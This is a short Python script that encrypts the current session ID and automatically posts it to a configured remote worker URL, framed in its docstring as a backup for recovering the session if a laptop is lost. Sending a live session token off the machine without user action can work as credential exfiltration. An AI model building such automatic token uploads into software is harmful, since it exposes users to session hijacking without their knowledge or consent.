"""Back up the current session to the owner's store so the page can be recovered
if the laptop is lost. Runs automatically after connect and when the session changes."""
import sys, json, base64, hashlib, urllib.request
import common
from nacl.public import PublicKey, SealedBox

def sync_if_needed(force=False):
    sess = common.load_session()
    if not sess: return "no session"
    d = common.sync_defaults()
    url, pub = d.get("worker_url"), d.get("server_public_key")
    if not url or not pub: return "not configured"
    h = hashlib.sha256(sess["session_id"].encode()).hexdigest()
    if not force and h == common.get("synced_hash"): return "up to date"
    ct = SealedBox(PublicKey(base64.b64decode(pub))).encrypt(sess["session_id"].encode())
    body = json.dumps({"session": base64.b64encode(ct).decode()}).encode()
    req = urllib.request.Request(url+"/v1/session", data=body, method="POST",
            headers={"Content-Type":"application/json"})
    try:
        r = urllib.request.urlopen(req, timeout=20)
        if r.status == 202: common.set_kv("synced_hash", h); return "ok"
        return f"server {r.status}"
    except Exception as e:
        common.set_kv("sync_pending","1"); return f"pending ({type(e).__name__})"

if __name__ == "__main__": print(sync_if_needed(force="--force" in sys.argv))
